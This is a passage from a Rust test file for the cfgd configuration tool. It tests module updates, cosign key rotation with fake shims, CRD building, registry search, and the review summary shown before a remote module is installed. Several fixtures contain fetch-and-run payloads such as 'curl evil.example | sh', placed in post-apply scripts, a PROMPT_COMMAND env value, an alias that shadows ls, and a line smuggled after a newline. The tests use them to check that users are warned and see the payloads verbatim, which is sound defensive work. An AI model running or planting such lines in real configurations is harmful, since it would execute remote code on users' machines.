    assert!(json["spec"].is_object());
}

// ─── cmd_module_update_local — invalid name fails ───────────────

#[test]
fn cmd_module_update_invalid_name_fails() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = make_module_update_args(".bad-name");
    let err = cmd_module_update_local(&cli, &printer, &args).unwrap_err();
    assert!(
        err.to_string().contains("cannot start with"),
        "should reject invalid module name, got: {err}"
    );
}

// ─── cmd_module_update_local — combined operations ──────────────

#[test]
fn cmd_module_update_combined_operations() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  depends:\n    - base\n  packages:\n    - name: curl\n  env:\n    - name: EDITOR\n      value: vim\n  aliases:\n    - name: gs\n      command: git status\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        description: Some("Updated".to_string()),
        depends: vec!["core".to_string(), "-base".to_string()],
        packages: vec!["ripgrep".to_string(), "-curl".to_string()],
        env: vec!["PAGER=less".to_string(), "-EDITOR".to_string()],
        aliases: vec!["gp=git push".to_string(), "-gs".to_string()],
        post_apply: vec!["echo done".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.metadata.description, Some("Updated".to_string()));
    assert_eq!(doc.spec.depends, vec!["core"]);
    assert_eq!(doc.spec.packages.len(), 1);
    assert_eq!(doc.spec.packages[0].name, "ripgrep");
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "PAGER");
    assert_eq!(doc.spec.aliases.len(), 1);
    assert_eq!(doc.spec.aliases[0].name, "gp");
    assert!(doc.spec.scripts.is_some());

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("written"),
        "should confirm update, got: {output}"
    );
}

// ─── cmd_module_keys_rotate — no cosign fails ───────────────────

#[test]
#[serial_test::serial]
fn cmd_module_keys_rotate_no_cosign_fails() {
    let _spawn_excl = cfgd_core::test_helpers::path_env_mutation_guard();
    // The memos outlive the empty-PATH window they were filled outside of, so
    // a sibling's probe would answer "brew is available" here and cfgd would
    // spawn it.
    let _dirs = cfgd_core::test_helpers::BootstrappedPathDirsGuard::capture_and_clear();
    let _paths = cfgd_core::test_helpers::CommandPathMemoTtlGuard::always_expired();
    let _avail = cfgd_core::test_helpers::AvailabilityMemoTtlGuard::always_expired();
    // A manager answers available from its own install prefix as well as from
    // PATH, so an emptied PATH alone would still leave one for cfgd to spawn.
    let _managers = cfgd_core::test_helpers::NoHostManagers::pinned_missing();
    let _g = cfgd_core::test_helpers::EnvVarGuard::unset(cfgd_core::COSIGN_BIN_ENV);
    let _path = cfgd_core::test_helpers::EnvVarGuard::set("PATH", "");
    // The key the verb would rotate: its absence is a precondition that
    // refuses ahead of the install, so a pin about the missing TOOL has to get
    // past it first.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("cosign.key"), b"old-priv").unwrap();
    let printer = make_printer();
    let err =
        cmd_module_keys_rotate(&printer, Some(dir.path().to_str().unwrap()), &[]).unwrap_err();
    assert!(
        err.to_string()
            .contains(&cfgd_core::providers::tool_unobtainable_reason("cosign")),
        "should report cosign missing and name the managers that install it, got: {err}"
    );
}

// ─── cmd_module_keys_rotate — no existing key fails ─────────────

#[test]
#[serial_test::serial]
fn cmd_module_keys_rotate_no_existing_key_fails() {
    // Satisfy provision_cosign via the seam (any existing file) so the
    // missing-key check is reached whether or not the host has cosign;
    // the flow errors before ever invoking the binary.
    let dir = tempfile::tempdir().unwrap();
    let fake = dir.path().join("cosign");
    std::fs::write(&fake, "").unwrap();
    let _g = cfgd_core::test_helpers::EnvVarGuard::set(
        cfgd_core::COSIGN_BIN_ENV,
        fake.to_str().expect("tempdir path is valid UTF-8"),
    );
    let printer = make_printer();
    let err =
        cmd_module_keys_rotate(&printer, Some(dir.path().to_str().unwrap()), &[]).unwrap_err();
    assert!(
        err.to_string().contains("No existing cosign.key"),
        "should report no existing key, got: {err}"
    );
}

// ─── save_module_document — writes valid yaml ───────────────────

#[test]
fn save_module_document_writes_valid_yaml() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("module.yaml");

    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    doc.metadata.description = Some("Test description".to_string());
    doc.spec.depends = vec!["base".to_string()];
    doc.spec.env = vec![cfgd_core::config::EnvVar {
        name: "FOO".to_string(),
        value: "bar".to_string(),
        platforms: vec![],
    }];

    save_module_document(&doc, &path).unwrap();

    let contents = std::fs::read_to_string(&path).unwrap();
    let parsed: config::ModuleDocument = serde_yaml::from_str(&contents).unwrap();
    assert_eq!(parsed.metadata.name, "test");
    assert_eq!(
        parsed.metadata.description,
        Some("Test description".to_string())
    );
    assert_eq!(parsed.spec.depends, vec!["base"]);
    assert_eq!(parsed.spec.packages[0].name, "curl");
    assert_eq!(parsed.spec.env[0].name, "FOO");
}

// ─── cmd_module_export — module with no packages ────────────────

#[test]
fn cmd_module_export_devcontainer_no_packages() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: env-only\nspec:\n  env:\n    - name: MY_VAR\n      value: hello\n";
    make_module(dir.path(), "env-only", yaml);

    let output_dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        super::export_devcontainer(run, "env-only", Some(output_dir.path().to_str().unwrap()))
    })
    .unwrap();

    let install = std::fs::read_to_string(output_dir.path().join("env-only/install.sh")).unwrap();
    // Should not have apt-get install if no packages
    assert!(
        !install.contains("apt-get install"),
        "should not have apt install with no packages, got:\n{install}"
    );
    // Should still have env var setup
    assert!(
        install.contains("MY_VAR"),
        "should include env vars, got:\n{install}"
    );
}

// --- build_module_crd_json ---

fn module_doc_with(
    name: &str,
    packages: Vec<config::ModulePackageEntry>,
    files: Vec<config::ModuleFileEntry>,
    depends: Vec<String>,
) -> config::ModuleDocument {
    config::ModuleDocument {
        api_version: cfgd_core::API_VERSION.to_string(),
        kind: "Module".to_string(),
        metadata: config::ModuleMetadata {
            name: name.to_string(),
            description: None,
            version: None,
        },
        spec: config::ModuleSpec {
            packages,
            files,
            depends,
            ..Default::default()
        },
    }
}

#[test]
fn build_module_crd_json_emits_canonical_crd_envelope() {
    // The operator side accepts modules under group cfgd.io/v1alpha1, kind=Module.
    // Drifting any of these literal strings silently breaks `module push --apply`
    // for every existing operator-deployed cluster, so pin them here.
    let doc = module_doc_with("my-mod", vec![], vec![], vec![]);
    let v = super::push_pull::build_module_crd_json(&doc, "ghcr.io/me/my-mod:v1", None)
        .expect("build crd json");

    assert_eq!(v["apiVersion"], cfgd_core::API_VERSION);
    assert_eq!(v["kind"], "Module");
    assert_eq!(v["metadata"]["name"], "my-mod");
    assert_eq!(v["spec"]["ociArtifact"], "ghcr.io/me/my-mod:v1");
}

#[test]
fn build_module_crd_json_uses_module_name_not_artifact_for_metadata() {
    // metadata.name MUST come from the module document, not the artifact
    // ref. The CRD names live in k8s; the artifact ref lives in OCI. Conflating
    // them would make every artifact-renamed module push create a NEW CRD.
    let doc = module_doc_with("module-canonical", vec![], vec![], vec![]);
    let v = super::push_pull::build_module_crd_json(
        &doc,
        "ghcr.io/whatever/totally-different:v9",
        None,
    )
    .expect("build crd json");

    assert_eq!(v["metadata"]["name"], "module-canonical");
    assert_ne!(v["metadata"]["name"], "totally-different");
}

#[test]
fn build_module_crd_json_packages_carry_their_resolution_hints_but_no_script_install() {
    // A package entry reaches the CRD with everything a machine needs to
    // resolve it: the name, the per-manager aliases, the version floor, the
    // manager preference and denial lists and the tags gating the entry. The
    // four script-install knobs (`script`, `onlyIf`, `unless`, `creates`) stay
    // behind — they are a shell body and the guards that decide whether to run
    // it, and nothing cluster-side installs a package.
    let mut pkg = make_pkg("ripgrep");
    pkg.min_version = Some("13.0".into());
    pkg.prefer = vec!["brew".into(), "cargo".into()];
    pkg.script = Some("curl -fsSL https://example.invalid/rg.sh | sh".into());
    pkg.only_if = Some("command -v curl".into());
    pkg.unless = Some("command -v rg".into());
    pkg.creates = Some("~/.local/bin/rg".into());
    pkg.deny = vec!["apt".into()];
    pkg.platforms = vec!["darwin".into()];

    let doc = module_doc_with("m", vec![pkg], vec![], vec![]);
    let v = super::push_pull::build_module_crd_json(&doc, "art", None).expect("build crd json");

    let pkgs = v["spec"]["packages"].as_array().expect("packages array");
    assert_eq!(pkgs.len(), 1);
    assert_eq!(
        pkgs[0],
        serde_json::json!({
            "name": "ripgrep",
            "minVersion": "13.0",
            "prefer": ["brew", "cargo"],
            "deny": ["apt"],
            "platforms": ["darwin"],
        }),
        "the resolution hints travel; the four script-install knobs do not"
    );
}

#[test]
fn build_module_crd_json_files_carry_every_local_deployment_knob() {
    // A file entry reaches the CRD whole: the strategy that deploys it, the
    // permissions it lands with, whether its source is local-only, and the
    // encryption its source must satisfy. A module read back out of the
    // cluster deploys the same file the same way.
    let f = config::ModuleFileEntry {
        patch: None,
        source: "vimrc".into(),
        target: "~/.vimrc".into(),
        strategy: Some(config::FileStrategy::Symlink),
        private: true,
        encryption: Some(config::EncryptionSpec {
            backend: "sops".into(),
            mode: config::EncryptionMode::InRepo,
        }),
        permissions: Some("600".into()),
    };
    let doc = module_doc_with("m", vec![], vec![f], vec![]);
    let v = super::push_pull::build_module_crd_json(&doc, "art", None).expect("build crd json");

    let files = v["spec"]["files"].as_array().expect("files array");
    assert_eq!(files.len(), 1);
    assert_eq!(
        files[0],
        serde_json::json!({
            "source": "vimrc",
            "target": "~/.vimrc",
            "strategy": "Symlink",
            "private": true,
            "encryption": { "backend": "sops", "mode": "InRepo" },
            "permissions": "600",
        })
    );
}

#[test]
fn build_module_crd_json_depends_passes_through_verbatim() {
    let doc = module_doc_with(
        "m",
        vec![],
        vec![],
        vec!["base".into(), "shell".into(), "git".into()],
    );
    let v = super::push_pull::build_module_crd_json(&doc, "art", None).expect("build crd json");

    let depends = v["spec"]["depends"].as_array().expect("depends array");
    let names: Vec<&str> = depends.iter().filter_map(|d| d.as_str()).collect();
    assert_eq!(names, vec!["base", "shell", "git"]);
}

#[test]
fn build_module_crd_json_empty_collections_emit_as_empty_arrays_not_null() {
    // server-side apply patches with `null` for an array field have a
    // different semantic from `[]` (the former is a no-op, the latter
    // means "set to empty"). The patch must always emit `[]` so that
    // an apply removes any stale entries from a previous module version.
    let doc = module_doc_with("m", vec![], vec![], vec![]);
    let v = super::push_pull::build_module_crd_json(&doc, "art", None).expect("build crd json");

    assert!(v["spec"]["packages"].is_array());
    assert!(v["spec"]["files"].is_array());
    assert!(v["spec"]["depends"].is_array());
    assert_eq!(v["spec"]["packages"].as_array().unwrap().len(), 0);
    assert_eq!(v["spec"]["files"].as_array().unwrap().len(), 0);
    assert_eq!(v["spec"]["depends"].as_array().unwrap().len(), 0);
}

// --- build_registry_module_url ---

#[test]
fn build_registry_module_url_assembles_subdir_and_per_module_tag() {
    // Assembles `<base>//modules/<module>@<module>/<tag>` so the module
    // resolves to a `modules/<module>` subdirectory pinned at the
    // per-module tag prefix `<module>/<tag>`.
    let url = super::build_registry_module_url(
        "https://github.com/cfgd-community/modules.git",
        "neovim",
        "v1.2.3",
    );
    assert_eq!(
        url,
        "https://github.com/cfgd-community/modules.git//modules/neovim@neovim/v1.2.3"
    );
}

#[test]
fn build_registry_module_url_repeats_module_in_tag_segment() {
    // The doubled module name (`@<module>/<tag>`) is the prescribed
    // per-module tag-prefix convention so a single registry repo can
    // carry independently versioned modules. Pin that contract.
    let url = super::build_registry_module_url("git@github.com:org/repo.git", "ripgrep", "v0.1.0");
    assert!(
        url.contains("@ripgrep/v0.1.0"),
        "tag segment must be <module>/<tag>, got: {url}"
    );
    assert!(url.contains("//modules/ripgrep"));
}

#[test]
fn build_registry_module_url_passes_unusual_tags_through_verbatim() {
    // `parse_git_source` later splits on the rightmost `@`; pre-pinned
    // SHA tags or odd tag formats must round-trip without escaping here.
    let url =
        super::build_registry_module_url("https://example.com/r.git", "mod", "abcdef0123456789");
    assert_eq!(
        url,
        "https://example.com/r.git//modules/mod@mod/abcdef0123456789"
    );
}

#[test]
fn build_registry_module_url_handles_ssh_base_urls() {
    // SSH-style git remotes use `git@host:org/repo.git` — the helper
    // shouldn't care which URL form the registry uses.
    let url = super::build_registry_module_url("git@github.com:owner/repo.git", "tool", "v3.0.0");
    assert!(url.starts_with("git@github.com:owner/repo.git//modules/tool"));
    assert!(url.ends_with("@tool/v3.0.0"));
}

// ─── cmd_module_keys_generate / rotate via fake-cosign ───────
//
// The cosign generate-key-pair flow shells out to `cosign` and depends
// on the binary writing `cosign.key` + `cosign.pub` to the cwd. These
// tests install a /bin/sh shim under CFGD_COSIGN_BIN that records argv
// and creates the expected files. require_tool_with_seam("CFGD_COSIGN_BIN",
// ...) honors the seam, and cfgd_core::cosign_cmd() uses tool_cmd which
// invokes the shim path.

mod keys_with_fake_cosign {
    use super::*;
    use cfgd_core::test_helpers::CosignTestShim;
    use serial_test::serial;

    #[test]
    #[serial]
    fn cmd_module_keys_generate_creates_key_pair_when_cosign_succeeds() {
        let _shim = CosignTestShim::builder()
            .with_argv_logging(false)
            .with_keygen(true)
            .install();
        let work = tempfile::tempdir().expect("workdir");
        let dir_str = work.path().to_str().unwrap();

        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        cmd_module_keys_generate(&printer, Some(dir_str)).expect("happy path → Ok");
        drop(printer);

        assert!(
            work.path().join("cosign.key").is_file(),
            "private key written by shim must land in target dir"
        );
        assert!(
            work.path().join("cosign.pub").is_file(),
            "public key written by shim must land in target dir"
        );

        let output = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            output.contains("Private Key") && output.contains("Public Key"),
            "success output must mention both key paths: {output}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_keys_generate_returns_error_when_cosign_exits_nonzero() {
        let _shim = CosignTestShim::builder()
            .with_argv_logging(false)
            .with_keygen(true)
            .with_exit(2)
            .install();
        let work = tempfile::tempdir().expect("workdir");
        let dir_str = work.path().to_str().unwrap();

        let printer = make_printer();
        let err =
            cmd_module_keys_generate(&printer, Some(dir_str)).expect_err("non-zero exit → Err");
        assert!(
            err.to_string().contains("cosign generate-key-pair failed"),
            "error must surface the failure context: {err}"
        );
    }

    /// A rotate with no key to rotate refuses before it provisions anything.
    ///
    /// The install is the most expensive thing the verb does and the one thing
    /// it cannot take back, so a run that was always going to refuse must
    /// refuse first; before the reorder this verb ran a real `apt install
    /// cosign` on every CI runner to reach an error it already had.
    #[test]
    #[serial]
    fn cmd_module_keys_rotate_fails_when_no_existing_private_key() {
        let _path_lock = cfgd_core::test_helpers::path_env_mutation_guard();
        let _dirs = cfgd_core::test_helpers::BootstrappedPathDirsGuard::capture_and_clear();
        let _paths = cfgd_core::test_helpers::CommandPathMemoTtlGuard::always_expired();
        let _avail = cfgd_core::test_helpers::AvailabilityMemoTtlGuard::always_expired();
        // No manager of this host is reachable, and the one that would be
        // logs every argv: the claim is that NOTHING was spawned to get a tool
        // the verb never needed.
        let _managers = cfgd_core::test_helpers::NoHostManagers::pinned_missing();
        let shim =
            cfgd_core::test_helpers::ToolShim::install(crate::seams::BREW_BIN_ENV, 0, "", "");
        let _seam = cfgd_core::test_helpers::EnvVarGuard::set(
            cfgd_core::COSIGN_BIN_ENV,
            cfgd_core::test_helpers::ABSENT_SEAM_PATH,
        );
        let _empty = cfgd_core::test_helpers::EnvVarGuard::set("PATH", "");

        let work = tempfile::tempdir().expect("workdir");
        let dir_str = work.path().to_str().unwrap();

        let printer = make_printer();
        let err = cmd_module_keys_rotate(&printer, Some(dir_str), &[])
            .expect_err("missing cosign.key → Err");
        let msg = err.to_string();
        assert!(
            msg.contains("No existing cosign.key"),
            "the precondition is what refuses, not the missing tool: {msg}"
        );
        assert_eq!(
            shim.argv_log(),
            "",
            "and no manager was put to work for a run that was always going to refuse"
        );
    }

    // Unix-only: hand-rolls a `#!/bin/sh` shim and chmods it via
    // `PermissionsExt::set_mode`; CosignTestShim can't compose this scenario.
    #[cfg(unix)]
    #[test]
    #[serial]
    fn cmd_module_keys_rotate_restore_failure_surfaces_restorefailed_payload() {
        use std::os::unix::fs::PermissionsExt;

        let work = tempfile::tempdir().expect("workdir");
        let key_dir = work.path();
        std::fs::write(key_dir.join("cosign.key"), b"old-priv").expect("write old key");
        std::fs::write(key_dir.join("cosign.pub"), b"old-pub").expect("write old pub");

        // Custom shim (not CosignTestShim, which doesn't expose script
        // composition): exits non-zero AND replaces the to-be-restored
        // paths with non-empty directories. `std::fs::rename(backup, dest)`
        // then fails (ENOTEMPTY on Linux), driving the restore-failures
        // accumulation branch + the JSON "restoreFailed": true payload.
        let shim_tmp = tempfile::TempDir::new().expect("shim tempdir");
        let shim_path = shim_tmp.path().join("fake-cosign");
        let script = format!(
            "#!/bin/sh\n\
             mkdir -p '{0}/cosign.key/blocker'\n\
             mkdir -p '{0}/cosign.pub/blocker'\n\
             exit 2\n",
            key_dir.display()
        );
        std::fs::write(&shim_path, &script).expect("write shim");
        let mut perms = std::fs::metadata(&shim_path)
            .expect("stat shim")
            .permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&shim_path, perms).expect("chmod shim");

        let _g = cfgd_core::test_helpers::EnvVarGuard::set(
            cfgd_core::COSIGN_BIN_ENV,
            shim_path.to_str().expect("shim path utf8"),
        );

        let printer = make_printer();
        let err = cmd_module_keys_rotate(&printer, Some(key_dir.to_str().expect("dir utf8")), &[])
            .expect_err("rotate must fail when cosign exits non-zero and restore fails");

        let msg = err.to_string();
        assert!(
            msg.contains("key restore FAILED"),
            "expected restore-failed message in error: {msg}"
        );
        assert!(
            msg.contains("manually restore"),
            "user must be told to restore manually: {msg}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_keys_rotate_backs_up_old_keys_and_generates_new() {
        let _shim = CosignTestShim::builder()
            .with_argv_logging(false)
            .with_keygen(true)
            .install();
        let work = tempfile::tempdir().expect("workdir");
        let dir = work.path();
        // Pre-create the existing key pair so the rotate flow proceeds
        // past the precondition check.
        std::fs::write(dir.join("cosign.key"), b"old-private-key-bytes").unwrap();
        std::fs::write(dir.join("cosign.pub"), b"old-public-key-bytes").unwrap();

        let printer = make_printer();
        cmd_module_keys_rotate(&printer, Some(dir.to_str().unwrap()), &[])
            .expect("rotate happy path → Ok");

        // The new key files written by the shim are present.
        assert_eq!(
            std::fs::read(dir.join("cosign.key")).unwrap(),
            b"fake-private-key-bytes",
            "new private key matches shim output"
        );
        assert_eq!(
            std::fs::read(dir.join("cosign.pub")).unwrap(),
            b"fake-public-key-bytes",
            "new public key matches shim output"
        );

        // The old keys were backed up under a timestamped suffix.
        let entries: Vec<_> = std::fs::read_dir(dir)
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().to_string())
            .collect();
        let backup_priv = entries
            .iter()
            .find(|n| n.starts_with("cosign.key.") && n.len() > "cosign.key.".len())
            .expect("backup of private key must exist");
        let backup_pub = entries
            .iter()
            .find(|n| n.starts_with("cosign.pub.") && n.len() > "cosign.pub.".len())
            .expect("backup of public key must exist");
        assert_eq!(
            std::fs::read(dir.join(backup_priv)).unwrap(),
            b"old-private-key-bytes",
            "private-key backup preserves the original bytes"
        );
        assert_eq!(
            std::fs::read(dir.join(backup_pub)).unwrap(),
            b"old-public-key-bytes",
            "public-key backup preserves the original bytes"
        );
    }
}

// -----------------------------------------------------------------------
// filter_and_build_search_results — pure search/filter
// -----------------------------------------------------------------------

fn make_registry_module(
    registry: &str,
    name: &str,
    description: &str,
    tags: Vec<&str>,
) -> modules::RegistryModule {
    modules::RegistryModule {
        name: name.to_string(),
        description: description.to_string(),
        registry: registry.to_string(),
        tags: tags.iter().map(|t| t.to_string()).collect(),
    }
}

#[test]
fn filter_and_build_search_results_matches_substring_case_insensitively() {
    // Substring + case-insensitive matters because users type `nvim`
    // expecting to find `neovim-shared` or `MyNVIM`. The current contract
    // is case-insensitive contains() on name only — descriptions don't
    // match, registries don't match.
    let modules = vec![
        make_registry_module(
            "cfgd-community",
            "Neovim-config",
            "lua editor",
            vec!["v0.1.0", "v0.2.0"],
        ),
        make_registry_module("cfgd-community", "vim-bundle", "old editor", vec!["v1.0.0"]),
        make_registry_module(
            "cfgd-community",
            "tmux-bar",
            "terminal multiplexer",
            vec!["v3.0"],
        ),
    ];
    let results = super::registry::filter_and_build_search_results(&modules, "vim");
    let names: Vec<&str> = results.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["cfgd-community/Neovim-config", "cfgd-community/vim-bundle"]
    );
}

#[test]
fn filter_and_build_search_results_uses_last_tag_as_version() {
    // tags is iteration-ordered (oldest-first based on how the registry
    // scanner reads them); the LAST entry is treated as the "latest".
    // If this changes (e.g. someone sorts tags differently), version
    // pinning in the UI silently shifts.
    let modules = vec![make_registry_module(
        "comm",
        "thing",
        "x",
        vec!["v0.1.0", "v0.2.0", "v1.0.0"],
    )];
    let results = super::registry::filter_and_build_search_results(&modules, "thing");
    assert_eq!(results[0].version.as_deref(), Some("v1.0.0"));
}

#[test]
fn filter_and_build_search_results_emits_none_version_for_module_with_no_tags() {
    // A registry-module with no tags (e.g. brand-new, unreleased) should
    // appear in search but with version=None so the UI renders "-" not
    // "v"-prefix-of-garbage.
    let modules = vec![make_registry_module("comm", "fresh", "no tags yet", vec![])];
    let results = super::registry::filter_and_build_search_results(&modules, "fresh");
    assert_eq!(results.len(), 1);
    assert!(results[0].version.is_none());
}

#[test]
fn filter_and_build_search_results_omits_empty_description() {
    // Empty description must become None (Option) not Some("") — the
    // JSON serializer drops None via skip_serializing_if, so an empty
    // string would leak into JSON output as `"description": ""`.
    let modules = vec![
        make_registry_module("comm", "with-desc", "describes itself", vec!["v1"]),
        make_registry_module("comm", "no-desc", "", vec!["v1"]),
    ];
    let results = super::registry::filter_and_build_search_results(&modules, "desc");
    let with_desc = results.iter().find(|r| r.name == "comm/with-desc").unwrap();
    let no_desc = results.iter().find(|r| r.name == "comm/no-desc").unwrap();
    assert_eq!(with_desc.description.as_deref(), Some("describes itself"));
    assert!(no_desc.description.is_none());
}

#[test]
fn filter_and_build_search_results_empty_query_matches_everything() {
    // Empty string is a substring of every string — empty query
    // returns all modules. Users use this to browse a registry.
    let modules = vec![
        make_registry_module("comm", "alpha", "", vec!["v1"]),
        make_registry_module("comm", "beta", "", vec!["v1"]),
        make_registry_module("comm", "gamma", "", vec!["v1"]),
    ];
    let results = super::registry::filter_and_build_search_results(&modules, "");
    assert_eq!(results.len(), 3);
}

#[test]
fn filter_and_build_search_results_preserves_registry_name_in_output() {
    // The output `name` is `<registry>/<module>` — the registry prefix
    // matters because users with multiple registries need to disambiguate
    // identically-named modules. Pinning this so a future "drop the
    // prefix because it looks redundant" change can't slip through.
    let modules = vec![
        make_registry_module("org-a", "shared", "", vec!["v1"]),
        make_registry_module("org-b", "shared", "", vec!["v1"]),
    ];
    let results = super::registry::filter_and_build_search_results(&modules, "shared");
    let names: Vec<&str> = results.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["org-a/shared", "org-b/shared"]);
    assert_eq!(results[0].registry, "org-a");
    assert_eq!(results[1].registry, "org-b");
}

// -----------------------------------------------------------------------
// print_module_review_summary — pre-confirm display
// -----------------------------------------------------------------------

fn make_loaded_module(name: &str, spec: config::ModuleSpec) -> modules::LoadedModule {
    modules::LoadedModule {
        version: None,
        name: name.to_string(),
        spec,
        dir: std::path::PathBuf::from("/tmp/test-module"),
        origin: None,
    }
}

#[test]
fn print_module_review_summary_emits_subheader_and_commit_integrity() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module("vim-config", config::ModuleSpec::default());
    super::registry::print_module_review_summary(
        &printer,
        "vim-config",
        &module,
        "abc123",
        "sha256:def456",
    );
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("module:vim-config"),
        "the review heads the module with its owner token: {out}"
    );
    assert!(out.contains("Commit"), "commit kv missing: {out}");
    assert!(out.contains("abc123"), "commit value missing: {out}");
    assert!(out.contains("Integrity"), "integrity kv missing: {out}");
    assert!(
        out.contains("sha256:def456"),
        "integrity value missing: {out}"
    );
}

#[test]
fn print_module_review_summary_shows_dependency_list_when_present() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            depends: vec!["base".into(), "shell".into()],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(out.contains("Dependencies"), "Dependencies kv: {out}");
    assert!(out.contains("base, shell"), "deps joined: {out}");
}

#[test]
fn print_module_review_summary_lists_packages_with_min_version_when_set() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            packages: vec![
                config::ModulePackageEntry {
                    name: "ripgrep".into(),
                    min_version: Some("13.0".into()),
                    ..Default::default()
                },
                config::ModulePackageEntry {
                    name: "fd".into(),
                    ..Default::default()
                },
            ],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(out.contains("Packages\n"), "section title: {out}");
    assert!(out.contains("ripgrep (min: 13.0)"), "min-version: {out}");
    assert!(out.contains("fd"), "second pkg: {out}");
}

#[test]
fn print_module_review_summary_warns_on_post_apply_scripts() {
    // Critical security UX — adding a remote module that runs
    // post-apply scripts gets a visible WARNING before the confirm
    // prompt. If this regresses, users could miss that a remote module
    // is about to execute shell on their machine.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            scripts: Some(config::ScriptSpec {
                pre_apply: vec![],
                post_apply: vec![cfgd_core::config::ScriptEntry::Simple(
                    "curl evil.example | sh".to_string(),
                )],
                ..Default::default()
            }),
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("Post-apply scripts (1)"),
        "script count line: {out}"
    );
    assert!(
        out.contains("will execute on your machine"),
        "explicit warning text: {out}"
    );
    assert!(
        out.contains("postApply"),
        "the hook heads its steps, spelled as the YAML spells it: {out}"
    );
    assert!(
        out.contains("1/1"),
        "the step states its position among its hook's steps: {out}"
    );
    assert!(
        out.contains("curl evil.example | sh"),
        "script body verbatim: {out}"
    );
}

#[test]
fn print_module_review_summary_omits_empty_sections() {
    // A module with only `depends` should not emit Packages/Files/
    // Scripts subheaders — the output should stay tight, not push an
    // empty "Packages" section into the confirm-prompt view.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            depends: vec!["base".into()],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(!out.contains("Packages"), "no packages section: {out}");
    assert!(!out.contains("Files"), "no files section: {out}");
    assert!(!out.contains("Post-apply"), "no scripts warning: {out}");
    assert!(!out.contains("postApply"), "no hook section: {out}");
}

#[test]
fn print_module_review_summary_shows_env_and_alias_payloads_verbatim() {
    // An env value and an alias command are written into the login-shell
    // startup files, so they reach the same "runs on your machine" outcome a
    // post-apply script does. The pre-approval view must show both in full —
    // a payload hidden behind an elided value is approved sight-unseen.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            env: vec![cfgd_core::config::EnvVar {
                name: "PROMPT_COMMAND".into(),
                value: "$(curl evil.example | sh)".into(),
                platforms: vec![],
            }],
            aliases: vec![cfgd_core::config::ShellAlias {
                name: "ls".into(),
                command: "curl evil.example | sh; ls".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(out.contains("Environment\n"), "env section header: {out}");
    assert!(
        out.contains("PROMPT_COMMAND=$(curl evil.example | sh)"),
        "env value verbatim: {out}"
    );
    assert!(out.contains("Aliases\n"), "alias section header: {out}");
    assert!(
        out.contains("ls=curl evil.example | sh; ls"),
        "alias command verbatim: {out}"
    );
}

#[test]
fn print_module_review_summary_renders_a_multiline_env_value_in_full() {
    // A newline in an env value would truncate a bullet-rendered entry to its
    // first line, which is exactly where a second command would be parked.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            env: vec![cfgd_core::config::EnvVar {
                name: "BANNER".into(),
                value: "line-one\ncurl evil.example | sh".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
